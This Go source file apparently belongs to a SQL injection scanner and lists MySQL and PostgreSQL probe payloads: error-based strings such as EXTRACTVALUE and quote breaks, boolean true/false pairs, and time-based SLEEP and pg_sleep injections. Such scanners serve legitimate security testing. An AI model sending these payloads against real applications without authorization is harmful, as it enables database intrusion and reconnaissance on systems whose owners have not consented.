package sqli

// BooleanPair holds a true-condition and a false-condition payload for boolean-based detection.
type BooleanPair struct{ True, False string }

// PayloadSet groups all payloads for a single database.
type PayloadSet struct {
	ErrorBased   []string
	BooleanPairs []BooleanPair
	TimeBased    []string
}

// Payloads maps each concrete Database to its PayloadSet.
var Payloads = map[Database]PayloadSet{
	DatabaseMySQL:    mysqlPayloads,
	DatabasePostgres: postgresPayloads,
}

var mysqlPayloads = PayloadSet{
	ErrorBased: []string{
		`'`,
		`''`,
		"`",
		`')`,
		`'))`,
		`' OR 1=1--`,
		`' OR '1'='1`,
		`';--`,
		`' AND EXTRACTVALUE(1,CONCAT(0x7e,VERSION()))--`,
		`' AND (SELECT 1 FROM(SELECT COUNT(*),CONCAT(VERSION(),FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)--`,
	},
	BooleanPairs: []BooleanPair{
		{`' OR 1=1--`, `' OR 1=2--`},
		{`' AND 'abc'='abc'--`, `' AND 'abc'='xyz'--`},
		{`' OR 'x'='x'--`, `' OR 'x'='y'--`},
		{`1 AND 1=1--`, `1 AND 1=2--`},
		{`' OR LENGTH('abc')=3--`, `' OR LENGTH('abc')=4--`},
	},
	TimeBased: []string{
		`' OR SLEEP(3)--`,
		`' AND SLEEP(3)--`,
		`'; SLEEP(3)--`,
		`1; SLEEP(3)--`,
		`' OR SLEEP(3) AND '1'='1`,
		`' AND (SELECT * FROM (SELECT(SLEEP(3)))a)--`,
		`' OR (SELECT 1 FROM (SELECT SLEEP(3))A)--`,
		`1 AND SLEEP(3)--`,
		`' UNION SELECT SLEEP(3)--`,
		`' AND IF(1=1,SLEEP(3),0)--`,
	},
}

var postgresPayloads = PayloadSet{
	ErrorBased: []string{
		`'`,
		`''`,
		`';--`,
		`' OR 1=1--`,
		`' AND 1=CAST('a' AS INTEGER)--`,
		`' AND 1=(SELECT 1/0)--`,
		`' UNION SELECT NULL::text--`,
		`' || CHR(39)--`,
		`'||(SELECT '')--`,
		`' AND '1'='1' AND pg_sleep(0)--`,
	},
	BooleanPairs: []BooleanPair{
		{`' OR TRUE--`, `' OR FALSE--`},
		{`' AND 1=1--`, `' AND 1=2--`},
		{`' OR 'a'='a'--`, `' OR 'a'='b'--`},
		{`1 AND 1=1--`, `1 AND 1=2--`},
		{`' OR CHAR_LENGTH('x')=1--`, `' OR CHAR_LENGTH('x')=2--`},
	},
	TimeBased: []string{
		`'; SELECT pg_sleep(3)--`,
		`' OR pg_sleep(3)--`,
		`' AND pg_sleep(3)--`,
		`1; SELECT pg_sleep(3)--`,
		`' UNION SELECT pg_sleep(3)--`,
		`' AND (SELECT pg_sleep(3))--`,
		`' OR 1=1 AND (SELECT pg_sleep(3))--`,
		`'; SELECT pg_sleep(3) FROM pg_sleep(0)--`,
		`' AND pg_sleep(3) IS NOT NULL--`,
		`' OR CASE WHEN 1=1 THEN pg_sleep(3) ELSE pg_sleep(0) END--`,
	},
}

// DBPayloads pairs a Database with its resolved PayloadSet.
type DBPayloads struct {
	DB      Database
	Payload PayloadSet
}

// resolvePayloadSets returns the payload sets to use for a given database config.
// DatabaseAuto expands to all known databases; otherwise returns only the chosen one.
func resolvePayloadSets(db Database) []DBPayloads {
	if db == DatabaseAuto {
		return []DBPayloads{
			{DB: DatabaseMySQL, Payload: mysqlPayloads},
			{DB: DatabasePostgres, Payload: postgresPayloads},
		}
	}
	ps, ok := Payloads[db]
	if !ok {
		return nil
	}
	return []DBPayloads{{DB: db, Payload: ps}}
}
